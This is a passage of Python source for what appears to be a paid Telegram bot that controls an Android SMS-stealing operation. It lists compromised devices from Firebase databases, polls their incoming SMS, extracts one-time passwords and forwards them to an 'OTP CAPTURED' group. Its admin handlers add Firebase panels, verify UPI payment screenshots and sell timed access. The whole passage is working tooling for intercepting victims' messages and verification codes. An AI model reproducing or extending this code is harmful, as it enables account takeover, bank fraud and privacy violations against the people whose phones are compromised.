        logger.warning("SMS baseline unavailable: %s", exc)

    start_sms_monitor(
        context.bot, uid, chat_id, device_id, unlimited=True,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=info.get("fb_url", ""))

    text_msg = (
        "╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
        "🎲 𝐍𝐔𝐌𝐁𝐄𝐑 𝐆𝐄𝐍𝐄𝐑𝐀𝐓𝐄𝐃\n"
        "╰━━━━━━━━━━━━━━━━━━━━━━╯\n"
        "╭──────────────────────╮\n"
        f"📞 𝐏ʜᴏɴᴇ     › {phone}\n"
        "📡 𝐒ᴛᴀᴛᴜs    › 🟢 ONLINE\n"
        f"📞 𝐍ᴇᴛᴡᴏʀᴋ  › {network}\n"
        f"🤖 𝐀ɴᴅʀᴏɪᴅ   › {android}\n"
        f"🔋 𝐁ᴀᴛᴛᴇʀʏ  › {battery}\n"
        "╰──────────────────────╯\n"
        "╭━━━ 📡 𝐌𝐎𝐍𝐈𝐓𝐎𝐑 𝐒𝐓𝐀𝐓𝐔𝐒 ━━━╮\n"
        "✅ 𝐎𝐓𝐏 𝐌ᴏɴɪᴛᴏʀ › ACTIVE\n"
        "💬 𝐍ᴏᴛɪꜰɪᴄᴀᴛɪᴏɴ › ON\n"
        "╰━━━━━━━━━━━━━━━━━━━━━━╯"
    )
    await _safe_edit_callback_message(
        q, text_msg, parse_mode="Markdown",
        reply_markup=device_actions_kb(device_id, "online"))


# ============================================================
# SMS MONITOR + OTP GROUP FORWARD
# ============================================================
def _msg_fingerprint(ts_key: str, m: dict) -> str:
    sender = _extract_msg_sender(m)
    body = _extract_msg_body(m)
    tval = ""
    if isinstance(m, dict):
        for k in ("time", "timestamp", "receivedTime", "sentTime",
                  "dateTime", "createdAt"):
            v = m.get(k)
            if v is not None and str(v).strip():
                tval = str(v).strip()
                break
    return f"{ts_key}|{sender}|{body}|{tval}"


async def _delete_monitor_messages(bot, uid: int, chat_id: int, message_ids=None):
    state = sms_monitor_state.get(uid, {})
    ids = list(message_ids if message_ids is not None
               else state.get("sent_message_ids", []))
    if not ids:
        return
    for message_id in ids:
        try:
            await bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            pass
    if message_ids is None:
        state["sent_message_ids"] = []


async def _delete_monitor_status_message(bot, uid: int, chat_id: int):
    state = sms_monitor_state.get(uid, {})
    message_id = state.get("monitor_message_id")
    if not message_id:
        return
    try:
        await bot.delete_message(chat_id=chat_id, message_id=message_id)
    except Exception:
        pass
    state.pop("monitor_message_id", None)


def touch_sms_monitor(uid: int):
    state = sms_monitor_state.get(uid)
    if state:
        state["last_activity"] = time.monotonic()


def stop_sms_monitor(uid: int):
    task = sms_monitor_tasks.pop(uid, None)
    state = sms_monitor_state.get(uid)
    if state:
        bot = state.get("bot")
        chat_id = state.get("chat_id")
        if bot and chat_id:
            message_ids = list(state.get("sent_message_ids", []))
            if message_ids:
                asyncio.create_task(_delete_monitor_messages(bot, uid, chat_id, message_ids))
            asyncio.create_task(_delete_monitor_status_message(bot, uid, chat_id))
    if task and not task.done():
        task.cancel()
    sms_monitor_state.pop(uid, None)


async def _sms_monitor_loop(bot, uid: int, chat_id: int, device_id: str,
                             unlimited: bool = False,
                             baseline_fingerprints=None,
                             fb_url: str = "", state: dict = None):
    started = time.monotonic()
    seen_fingerprints = set(baseline_fingerprints or ())
    session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    real_cid = device_id
    resolved_fb_url = fb_url
    stop_reason = None
    try:
        tag, real_cid = _parse_prefixed(device_id)
        real_cid = real_cid.strip()
        if not resolved_fb_url:
            resolved_fb_url = (state or {}).get("fb_url") or _find_fb_url_by_tag(uid, tag)
        if not resolved_fb_url:
            return
        url_with_query = build_fb_endpoint(
            resolved_fb_url, f"messages/{real_cid}",
            query='orderBy="$key"&limitToLast=50')
        url_plain = build_fb_endpoint(resolved_fb_url, f"messages/{real_cid}")
        while True:
            if not unlimited and (time.monotonic() - started >= SMS_MONITOR_DURATION):
                break
            current_state = sms_monitor_state.get(uid)
            if current_state is None or current_state is not state:
                break
            if unlimited and uid not in ADMIN_IDS:
                last_activity = current_state.get("last_activity", started)
                if (time.monotonic() - last_activity) >= SMS_MONITOR_IDLE_TIMEOUT:
                    stop_reason = "idle"
                    break
            if uid not in ADMIN_IDS and not await has_access(uid):
                stop_reason = "revoked"
                break
            data, status, err = await fb_get_json(session, url_with_query,
                                                   retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                data, status, err = await fb_get_json(session, url_plain,
                                                       retries=0, timeout=6)
            if status != "SUCCESS" or not isinstance(data, (dict, list)) or not data:
                await asyncio.sleep(SMS_MONITOR_INTERVAL)
                continue
            pairs = _newest_with_keys(data, limit=50)
            current_fps = [(k, m, _msg_fingerprint(k, m)) for k, m in pairs]
            new_msgs = [(k, m, fp) for k, m, fp in current_fps
                        if fp not in seen_fingerprints]
            new_msgs.sort(key=lambda x: str(x[0]))
            for ts_key, m, fp in new_msgs:
                sender = _extract_msg_sender(m)
                body = _extract_msg_body(m) or "(no body)"
                when = _extract_msg_time(m, ts_key).replace(" | ", " • ")
                otp = _extract_otp(body)
                alert_lines = [
                    "💬 ʟɪᴠᴇ ꜱᴍꜱ ʀᴇᴄᴇɪᴠᴇᴅ!",
                    "〰️〰️〰️〰️〰️〰️〰️〰️〰️〰️",
                    "",
                    f"📱 ꜰrom: {sender}",
                    f"⏱️ ᴛime: {when}",
                    "",
                    f"{body}",
                ]
                if otp:
                    alert_lines.extend(["", f"🔑 ᴏᴛᴘ: `{otp}`"])
                alert_text = "\n".join(alert_lines)
                try:
                    sent_message = await bot.send_message(
                        chat_id=chat_id,
                        text=_bold_blockquote(alert_text),
                        parse_mode="HTML")
                    seen_fingerprints.add(fp)
                    st = sms_monitor_state.get(uid)
                    if st is not None and st is current_state:
                        st.setdefault("sent_message_ids", []).append(
                            sent_message.message_id)
                except Exception as e:
                    logger.error("[SMS MONITOR] notify error: %r", e)

                # OTP GROUP FORWARD
                otp_group_id = BOT_SETTINGS.get("otp_group_id", "")
                if otp_group_id and otp:
                    try:
                        device_info = user_sessions.get(uid, {}).get("devices", {}).get(device_id, {})
                        phone_display = str(device_info.get("phone") or real_cid)
                        short_phone = phone_display
                        if len(phone_display) >= 10:
                            short_phone = f"{phone_display[:6]}***{phone_display[-2:]}"
                        group_msg = (
                            "⚡ 🔑 𝐎𝐓𝐏 𝐂𝐀𝐏𝐓𝐔𝐑𝐄𝐃\n"
                            "━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"📱 {short_phone} · {tag}\n"
                            f"🔑 {real_cid}\n"
                            f"✉️ {sender}\n"
                            f"<blockquote>{html_escape(body)}</blockquote>\n"
                            f"↳ 🔑 𝐎𝐓𝐏 » <code>{otp}</code>\n"
                            "━━━━━━━━━━━━━━━━━━━━━━━\n"
                            f"👤 {uid} · 🕒 {datetime.now().strftime('%d-%m %I:%M %p')}"
                        )
                        await bot.send_message(
                            chat_id=otp_group_id,
                            text=group_msg,
                            parse_mode="HTML")
                    except Exception as e:
                        logger.warning("OTP group send failed: %r", e)

            if len(seen_fingerprints) > 500:
                seen_fingerprints = set(fp for _, _, fp in current_fps)
            await asyncio.sleep(SMS_MONITOR_INTERVAL)

        if not unlimited:
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=("⏱️ *SMS Monitor Auto-Stopped*"),
                    parse_mode="Markdown", reply_markup=connect_inline_kb(uid))
            except Exception:
                pass
        elif stop_reason == "idle":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote("⏱️ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗔𝗨𝗧𝗢-𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n⚠️ 𝟭𝟬 𝗺𝗶𝗻𝘂𝘁𝗲𝘀 𝗶𝗱𝗹𝗲"),
                    parse_mode="HTML", reply_markup=connect_inline_kb(uid))
            except Exception:
                pass
        elif stop_reason == "revoked":
            await _delete_monitor_messages(bot, uid, chat_id)
            await _delete_monitor_status_message(bot, uid, chat_id)
            try:
                await bot.send_message(
                    chat_id=chat_id,
                    text=_bold_blockquote("⛔ 𝗠𝗢𝗡𝗜𝗧𝗢𝗥 𝗦𝗧𝗢𝗣𝗣𝗘𝗗\n\n⚠️ 𝗔𝗰𝗰𝗲𝘀𝘀 𝗿𝗲𝘃𝗼𝗸𝗲𝗱"),
                    parse_mode="HTML", reply_markup=connect_inline_kb(uid))
            except Exception:
                pass
    except asyncio.CancelledError:
        raise
    except Exception as e:
        logger.error("[SMS MONITOR] crashed: %r", e)
    finally:
        try:
            await session.close()
        except Exception:
            pass
        current_state = sms_monitor_state.get(uid)
        if current_state is state:
            sms_monitor_state.pop(uid, None)
            sms_monitor_tasks.pop(uid, None)


def start_sms_monitor(bot, uid: int, chat_id: int, device_id: str,
                       unlimited: bool = False, baseline_fingerprints=None,
                       fb_url: str = ""):
    stop_sms_monitor(uid)
    now = time.monotonic()
    state = {
        "device_id": device_id, "chat_id": chat_id,
        "sent_message_ids": [], "bot": bot, "unlimited": unlimited,
        "baseline_fingerprints": set(baseline_fingerprints or ()),
        "fb_url": fb_url, "last_activity": now,
    }
    sms_monitor_state[uid] = state
    task = asyncio.create_task(_sms_monitor_loop(
        bot, uid, chat_id, device_id, unlimited=unlimited,
        baseline_fingerprints=baseline_fingerprints,
        fb_url=fb_url, state=state))
    sms_monitor_tasks[uid] = task


def _parse_prefixed(device_id: str):
    if "|" in device_id:
        parts = device_id.split("|", 1)
        return parts[0].strip(), parts[1].strip()
    return "", device_id.strip()


def _find_fb_url_by_tag(uid: int, tag: str) -> Optional[str]:
    for url, t in global_fb_list:
        if t == tag:
            return url
    sess = user_sessions.get(uid)
    if sess:
        for url, t in sess.get("fb_list", []):
            if t == tag:
                return url
    return None


# ============================================================
# DEVICE LIST / ACTIONS
# ============================================================
DEVICES_PER_PAGE = 6


def device_list_kb(devices: Dict[str, dict], mode: str = "online", page: int = 0):
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    start = page * DEVICES_PER_PAGE
    page_items = items[start:start + DEVICES_PER_PAGE]
    rows = []
    for cid, info in page_items:
        phone = str(info.get("phone") or "").strip()
        label = f"🟢 {cid}"
        if phone and phone not in ("—", "N/A"):
            label += f"  |  {phone}"
        rows.append([styled_button(label[:60], f"dev:{cid}", "success")])
    nav = []
    if page > 0:
        nav.append(styled_button("◀️ PREV", f"devpage:{page-1}", "primary"))
    nav.append(styled_button(f"📄 {page+1}/{total_pages}", "noop"))
    if page < total_pages - 1:
        nav.append(styled_button("NEXT ▶️", f"devpage:{page+1}", "primary"))
    rows.append(nav)
    rows.append([styled_button("🔄 REFRESH", "scan_active", "primary")])
    rows.append([styled_button("🔙 BACK", "menu_back", "danger")])
    return InlineKeyboardMarkup(rows)


def device_actions_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [
            styled_button("📩 ʟᴀꜱᴛ 5 ꜱᴍꜱ", f"sms:{device_id}", "primary"),
            styled_button("📱 ᴄʜᴀɴɢᴇ ɴᴜᴍʙᴇʀ", "generate_number", "success"),
        ],
        [styled_button("« ʙᴀᴄᴋ ᴛᴏ ᴍᴀɪɴ ᴍᴇɴᴜ", "menu_back", "danger")],
    ])


def sms_view_kb(device_id: str, mode: str = "online"):
    return InlineKeyboardMarkup([
        [styled_button("🔄 REFRESH", f"sms_refresh:{device_id}", "primary")],
        [styled_button("🎲 GENERATE AGAIN", "generate_number", "success")],
        [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "danger")],
    ])


def sms_monitor_kb(device_id: str):
    return InlineKeyboardMarkup([
        [styled_button("⛔ STOP SMS MONITOR", f"smsmon_stop:{device_id}", "danger")],
        [styled_button("🔙 BACK TO DEVICE", f"dev:{device_id}", "primary")],
    ])


def manage_fb_kb(uid: int):
    sess = user_sessions.get(uid, {})
    fb_list = sess.get("fb_list", [])
    rows = []
    for i, (url, tag) in enumerate(fb_list):
        short = fb_host_short(url)
        rows.append([styled_button(f"{tag} — {short}", f"fbnoop:{i}", "primary")])
        rows.append([
            styled_button("👁 VIEW", f"scan_fb:{i}", "success"),
            styled_button("🗑 DELETE", f"delete_fb:{i}", "danger"),
        ])
    if len(fb_list) < MAX_FIREBASES:
        rows.append([styled_button("➕ ADD FIREBASE", "add_fb", "success")])
    return InlineKeyboardMarkup(rows)


def firebase_connected_kb(uid: int):
    return InlineKeyboardMarkup([
        [styled_button("🔎 SCAN ACTIVE", "scan_active", "success")],
        [styled_button("🔗 MANAGE FIREBASE", "manage_firebase", "primary")],
    ])


def _build_device_view(device_id: str, info: dict):
    tag = info.get("fb_tag", "?")
    real_cid = info.get("real_cid", device_id)
    phone = info.get("phone") or "—"
    online = bool(info.get("online"))
    raw = info.get("raw") or {}
    network = _get_raw_attr(raw, ("network", "operator", "carrier", "simOperator"))
    android = _get_raw_attr(raw, ("android", "androidVersion", "os", "sdk", "version"))
    battery = _get_raw_attr(raw, ("battery", "batteryLevel", "battery_level", "bat"))
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    text = (
        "╭━━━━━━━━━━━━━━━━━━━━━━╮\n"
        "🎲 𝐍𝐔𝐌𝐁𝐄𝐑 𝐆𝐄𝐍𝐄𝐑𝐀𝐓𝐄𝐃\n"
        "╰━━━━━━━━━━━━━━━━━━━━━━╯\n"
        "╭──────────────────────╮\n"
        f"📞 𝐏ʜᴏɴᴇ     › {phone}\n"
        f"📡 𝐒ᴛᴀᴛᴜs    › {'🟢 ONLINE' if online else '🔴 OFFLINE'}\n"
        f"📞 𝐍ᴇᴛᴡᴏʀᴋ  › {network}\n"
        f"🤖 𝐀ɴᴅʀᴏɪᴅ   › {android}\n"
        f"🔋 𝐁ᴀᴛᴛᴇʀʏ  › {battery}\n"
        "╰──────────────────────╯"
    )
    mode = "online" if online else "offline"
    return text, device_actions_kb(device_id, mode), mode


async def _show_device_view(q, sess, device_id: str):
    info = sess.get("devices", {}).get(device_id)
    if not info:
        await _safe_edit_callback_message(
            q, "❌ *Device not found.*", parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔄 REFRESH", callback_data="scan_active")],
                [InlineKeyboardButton("🔙 BACK", callback_data="menu_back")],
            ]))
        return False
    text, markup, mode = _build_device_view(device_id, info)
    sess["current_device"] = device_id
    sess["mode"] = mode
    await _safe_edit_callback_message(q, text, parse_mode="Markdown",
                                       reply_markup=markup)
    return True


async def _show_cached_device_list(q, sess):
    devices = sess.get("devices", {})
    page = int(sess.get("device_page", 0) or 0)
    items = list(devices.items())[:80]
    total_pages = max(1, (len(items) + DEVICES_PER_PAGE - 1) // DEVICES_PER_PAGE)
    page = max(0, min(page, total_pages - 1))
    sess["device_page"] = page
    await q.edit_message_text(
        f"📞 *DEVICES INFO*\n\n"
        f"🟢 ONLINE : {sess.get('online_count', 0)}\n"
        f"🔴 OFFLINE : {sess.get('offline_count', 0)}\n"
        f"📊 TOTAL : {sess.get('total_count', 0)}",
        parse_mode="Markdown",
        reply_markup=device_list_kb(devices, mode="online", page=page))


# ============================================================
# ADMIN COMMAND
# ============================================================
async def admin_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid not in ADMIN_IDS:
        await update.message.reply_text("⛔ Admin only.")
        return
    _stop_admin_panel_live_task(uid)
    await update.message.reply_text(
        "👑 *ADMIN PANEL*\n\nSelect an action:",
        parse_mode="Markdown", reply_markup=admin_panel_kb())


# ============================================================
# PAYMENT APPROVAL
# ============================================================
async def payment_decision_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    if uid not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return
    data = q.data
    action, payment_id = data.split(":", 1)
    req = await db_get_payment(payment_id)
    if not req:
        await q.answer("Payment not found.", show_alert=True)
        return
    if req.status != "pending":
        await q.answer(f"Already {req.status}.", show_alert=True)
        return

    if action == "pay_approve":
        await db_update_payment_status(payment_id, "approved")
        exp = await db_grant_premium(req.telegram_id, req.hours)
        try:
            await context.bot.send_message(
                chat_id=req.telegram_id,
                text=_bold_blockquote(
                    "✅ 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗\n\n"
                    f"📦 𝗣𝗹𝗮𝗻 : {req.plan_label}\n"
                    f"💰 𝗔𝗺𝗼𝘂𝗻𝘁 : ₹{req.amount}\n\n"
                    "🎉 𝗔𝗰𝗰𝗲𝘀𝘀 𝗔𝗰𝘁𝗶𝘃𝗮𝘁𝗲𝗱!"),
                parse_mode="HTML")
        except Exception:
            pass
        try:
            await q.edit_message_caption(
                caption=(q.message.caption or "") + "\n\n✅ APPROVED",
                parse_mode="HTML")
        except Exception:
            try:
                await q.edit_message_text(
                    (q.message.text or "") + "\n\n✅ APPROVED",
                    parse_mode="HTML")
            except Exception:
                pass
    else:
        await db_update_payment_status(payment_id, "rejected")
        try:
            await context.bot.send_message(
                chat_id=req.telegram_id,
                text=_bold_blockquote(
                    "❌ 𝗣𝗔𝗬𝗠𝗘𝗡𝗧 𝗥𝗘𝗝𝗘𝗖𝗧𝗘𝗗\n\n"
                    "Aapne sahi se screenshot nahi bheja ya admin ne reject kar diya.\n\n"
                    "🔁 Dubara try karo."),
                parse_mode="HTML")
        except Exception:
            pass
        try:
            await q.edit_message_caption(
                caption=(q.message.caption or "") + "\n\n❌ REJECTED",
                parse_mode="HTML")
        except Exception:
            try:
                await q.edit_message_text(
                    (q.message.text or "") + "\n\n❌ REJECTED",
                    parse_mode="HTML")
            except Exception:
                pass


# ============================================================
# ADMIN TEXT INPUT
# ============================================================
async def admin_text_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global global_fb_list
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")
    if uid not in ADMIN_IDS or not action:
        return
    text = (update.message.text or "").strip()

    if action == "user_search":
        u = await db_search_user(text)
        context.user_data.pop("admin_action", None)
        if not u:
            await update.message.reply_text("❌ User not found.",
                                            reply_markup=admin_users_kb())
            return
        await update.message.reply_text(
            f"👤 *User Details*\n\n"
            f"🆔 ID: `{u.telegram_id}`\n"
            f"👤 Username: `@{u.username or 'N/A'}`\n"
            f"📛 Name: `{u.first_name or 'N/A'}`\n"
            f"📅 Registered: `{u.registered_at:%Y-%m-%d %H:%M}`\n"
            f"🕒 Last Active: `{u.last_active_at:%Y-%m-%d %H:%M}`\n"
            f"🎁 Trial Used: `{'Yes' if u.trial_used else 'No'}`\n"
            f"⏳ Trial Expires: `{u.trial_expires_at or 'N/A'}`\n"
            f"🚫 Banned: `{'Yes' if u.is_banned else 'No'}`\n"
            f"💎 Access: `{u.access_type}`\n"
            f"📅 Premium Expires: `{u.premium_expires_at or 'N/A'}`",
            parse_mode="Markdown", reply_markup=admin_users_kb())
        return

    if action in ("user_ban", "user_unban"):
        context.user_data.pop("admin_action", None)
        try:
            tid = int(text.strip())
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")
            return
        await db_ban_user(tid, action == "user_ban")
        await update.message.reply_text(
            f"{'✅ Banned' if action == 'user_ban' else '✅ Unbanned'}: `{tid}`",
            parse_mode="Markdown", reply_markup=admin_users_kb())
        return

    if action == "user_premium":
        context.user_data.pop("admin_action", None)
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text("❌ Format: `<id> <hours>`",
                                            parse_mode="Markdown")
            return
        try:
            tid = int(parts[0]); hrs = float(parts[1])
        except ValueError:
            await update.message.reply_text("❌ Invalid values.")
            return
        exp = await db_grant_premium(tid, hrs)
        if exp is None:
            await update.message.reply_text("❌ User not found in DB.")
            return
        await update.message.reply_text(
            f"💎 Premium granted to `{tid}`\nExpires: `{exp:%Y-%m-%d %H:%M UTC}`",
            parse_mode="Markdown", reply_markup=admin_users_kb())
        return

    if action == "user_revoke":
        context.user_data.pop("admin_action", None)
        try:
            tid = int(text.strip())
        except ValueError:
            await update.message.reply_text("❌ Invalid ID.")
            return
        await db_revoke_premium(tid)
        await update.message.reply_text(
            f"✅ Premium removed: `{tid}`",
            parse_mode="Markdown", reply_markup=admin_users_kb())
        return

    if action == "broadcast_db":
        context.user_data.pop("admin_action", None)
        ids = await db_get_all_user_ids()
        sent = failed = 0
        for tid in ids:
            try:
                await context.bot.send_message(chat_id=tid, text=text)
                sent += 1
            except Exception:
                failed += 1
        await update.message.reply_text(
            f"📢 *DB Broadcast Complete*\n\n"
            f"✅ Sent: `{sent}`\n❌ Failed: `{failed}`\n"
            f"👥 Total: `{len(ids)}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "gift_single":
        parts = text.split()
        if len(parts) != 2:
            await update.message.reply_text(
                "❌ Format: `<user_id> <hours>`", parse_mode="Markdown",
                reply_markup=admin_gift_kb())
            return
        try:
            target_uid = int(parts[0]); hours = float(parts[1])
        except ValueError:
            await update.message.reply_text("❌ Invalid values.",
                                            reply_markup=admin_gift_kb())
            return
        if hours <= 0 or hours > GIFT_ACCESS_MAX_HOURS:
            await update.message.reply_text("❌ Invalid hours.")
            return
        exp = await db_grant_premium(target_uid, hours)
        context.user_data.pop("admin_action", None)
        if exp is None:
            await update.message.reply_text("❌ User not found in DB.")
            return
        remaining = await get_user_remaining_text(target_uid)
        try:
            await context.bot.send_message(
                chat_id=target_uid,
                text=_bold_blockquote(
                    "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                    f"⏳ 𝗚𝗶𝗳𝘁𝗲𝗱 : {hours:g} 𝗛𝗼𝘂𝗿𝘀\n"
                    f"📊 𝗡𝗲𝘄 𝗔𝗰𝗰𝗲𝘀𝘀 : {remaining}"),
                parse_mode="HTML")
        except Exception as exc:
            logger.info("gift notify failed: %s", exc)
        await update.message.reply_text(
            f"✅ *Access Gifted*\n\n👤 `{target_uid}`\n⏳ `{hours:g}h`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "gift_all":
        try:
            hours = float(text.strip())
        except ValueError:
            await update.message.reply_text("❌ Invalid hours.")
            return
        context.user_data.pop("admin_action", None)
        ids = await db_get_all_user_ids()
        sent = failed = 0
        for tid in ids:
            try:
                exp = await db_grant_premium(tid, hours)
                if exp:
                    await context.bot.send_message(
                        chat_id=tid,
                        text=_bold_blockquote(
                            "🎁 𝗔𝗖𝗖𝗘𝗦𝗦 𝗚𝗜𝗙𝗧𝗘𝗗\n\n"
                            f"⏳ {hours:g} 𝗛𝗼𝘂𝗿𝘀"),
                        parse_mode="HTML")
                    sent += 1
            except Exception:
                failed += 1
        await update.message.reply_text(
            f"🎁 *Gift All Done*\n✅ `{sent}` ❌ `{failed}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "add_firebase":
        url = normalize_fb_url(text)
        if not url:
            await update.message.reply_text("❌ Invalid Firebase URL.")
            return
        if any(u == url for u, _ in global_fb_list):
            await update.message.reply_text("⚠️ Already added.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        if len(global_fb_list) >= MAX_FIREBASES:
            await update.message.reply_text(f"❌ Max {MAX_FIREBASES}.",
                                            reply_markup=admin_panel_kb())
            context.user_data.pop("admin_action", None)
            return
        msg = await update.message.reply_text("⏳ Validating Firebase...")
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
        try:
            clients, _ = await _try_fetch_clients(session, url)
            ok = bool(clients)
        finally:
            await session.close()
        if not ok:
            await msg.edit_text("❌ FIREBASE DEAD.", reply_markup=admin_back_kb())
            return
        new_tag = f"FB{len(global_fb_list) + 1}"
        global_fb_list.append((url, new_tag))
        _save_global_firebases()
        context.user_data.pop("admin_action", None)
        await refresh_global_device_cache()
        await msg.edit_text(
            f"✅ *Firebase Added*\n\n🔗 `{new_tag}`\n"
            f"📊 Panels: {len(global_fb_list)}/{MAX_FIREBASES}",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "add_channel":
        username = text
        if username.startswith("https://t.me/"):
            username = "@" + username.rstrip("/").rsplit("/", 1)[-1].split("?", 1)[0]
        if not re.fullmatch(r"@[A-Za-z0-9_]{5,32}", username):
            await update.message.reply_text(
                "❌ Valid public channel username bhejein.")
            return
        if any(str(c.get("id")).lower() == username.lower() for c in REQUIRED_CHANNELS):
            await update.message.reply_text("⚠️ Already added.")
            context.user_data.pop("admin_action", None)
            return
        try:
            chat = await context.bot.get_chat(username)
            title = chat.title or username
        except Exception:
            await update.message.reply_text("❌ Channel nahi mila.")
            return
        REQUIRED_CHANNELS.append({
            "id": username,
            "label": title,
            "url": f"https://t.me/{username.lstrip('@')}",
        })
        _save_required_channels()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            f"✅ Added: *{title}*",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "broadcast":
        context.user_data.pop("admin_action", None)
        ids = await db_get_all_user_ids()
        sent = failed = 0
        for target_uid in ids:
            try:
                await context.bot.send_message(chat_id=target_uid, text=text)
                sent += 1
            except Exception:
                failed += 1
        await update.message.reply_text(
            f"📢 Broadcast complete.\n✅ `{sent}` ❌ `{failed}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "set_upi":
        context.user_data.pop("admin_action", None)
        BOT_SETTINGS["upi_id"] = text.strip()
        _save_settings()
        await update.message.reply_text(
            f"✅ UPI set: `{text.strip()}`",
            parse_mode="Markdown", reply_markup=admin_panel_kb())
        return

    if action == "set_otp_group":
        context.user_data.pop("admin_action", None)
        gid = text.strip()
        logger.info(f"[OTP GROUP] trying to set: {gid}")
        try:
            chat = await context.bot.get_chat(gid)
            BOT_SETTINGS["otp_group_id"] = str(gid)
            _save_settings()
            logger.info(f"[OTP GROUP] saved: {gid} -> {chat.title}")
            await update.message.reply_text(
                f"✅ OTP Group set: *{chat.title}*",
                parse_mode="Markdown", reply_markup=admin_panel_kb())
        except Exception as e:
            logger.error(f"[OTP GROUP] failed: {e}")
            await update.message.reply_text(
                f"❌ Group access nahi mila: {e}\n\n"
                "Bot ko group me admin banao aur try karo.")
        return

    if action == "plan_add_hours":
        try:
            hours = int(text.strip())
            if hours <= 0:
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "❌ Sirf number bhejein (e.g. `3`).", parse_mode="Markdown")
            return
        context.user_data["plan_add_hours"] = hours
        context.user_data["admin_action"] = "plan_add_price"
        await update.message.reply_text(
            f"✅ Hours: *{hours}*\n\n"
            "Step 2: Ab *Price (₹)* bhejein.\n"
            "Example: `100`",
            parse_mode="Markdown")
        return

    if action == "plan_add_price":
        try:
            price = int(text.strip())
            if price <= 0:
                raise ValueError
        except ValueError:
            await update.message.reply_text(
                "❌ Sirf number bhejein (e.g. `100`).", parse_mode="Markdown")
            return
        hours = context.user_data.pop("plan_add_hours", 0)
        editing_key = context.user_data.pop("editing_plan_key", None)
        context.user_data.pop("admin_action", None)
        if not hours:
            await update.message.reply_text("❌ Kuch galat ho gaya. Dubara try karo.")
            return
        key = editing_key or f"{hours}h"
        label = f"{hours} Hours" if hours > 1 else "1 Hour"
        BOT_SETTINGS.setdefault("plans", {})[key] = {
            "hours": hours, "price": price, "label": label,
        }
        _save_settings()
        await update.message.reply_text(
            f"✅ *Plan Saved!*\n\n💎 {label} — ₹{price}",
            parse_mode="Markdown", reply_markup=admin_plans_kb())
        return


async def admin_photo_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    action = context.user_data.get("admin_action")

    if action == "set_qr" and uid in ADMIN_IDS and update.message.photo:
        file_id = update.message.photo[-1].file_id
        BOT_SETTINGS["qr_file_id"] = file_id
        _save_settings()
        context.user_data.pop("admin_action", None)
        await update.message.reply_text(
            "✅ QR Code set successfully!",
            reply_markup=admin_panel_kb())
        return

    pending = context.user_data.get("pending_plan")
    if pending and uid not in ADMIN_IDS and update.message.photo:
        file_id = update.message.photo[-1].file_id
        payment_id = "PAY-" + "".join(random.choices("ABCDEFGHJKLMNPQRSTUVWXYZ0123456789", k=8))
        await db_create_payment(
            payment_id=payment_id,
            telegram_id=uid,
            plan_key=pending["key"],
            plan_label=pending["label"],
            hours=int(pending["hours"]),
            amount=int(pending["price"]),
            screenshot_file_id=file_id,
        )
        context.user_data.pop("pending_plan", None)
        await update.message.reply_text(
            _bold_blockquote(
                "• 𝗣𝗮𝘆𝗺𝗲𝗻𝘁 𝘀𝗰𝗿𝗲𝗲𝗻𝘀𝗵𝗼𝘁 𝗿𝗲𝗰𝗲𝗶𝘃𝗲𝗱\n\n"
                f"🆔 𝗜𝗗: {payment_id}\n"
                f"📦 𝗣𝗹𝗮𝗻: {pending['label']}\n"
                f"💰 𝗔𝗺𝗼𝘂𝗻𝘁: ₹{pending['price']}\n\n"
                "⏳ 𝗔𝗱𝗺𝗶𝗻 𝗮𝗽𝗽𝗿𝗼𝘃𝗮𝗹 𝗸𝗮 𝗶𝗻𝘁𝗲𝘇𝗮𝗮𝗿 𝗵𝗮𝗶.\n"
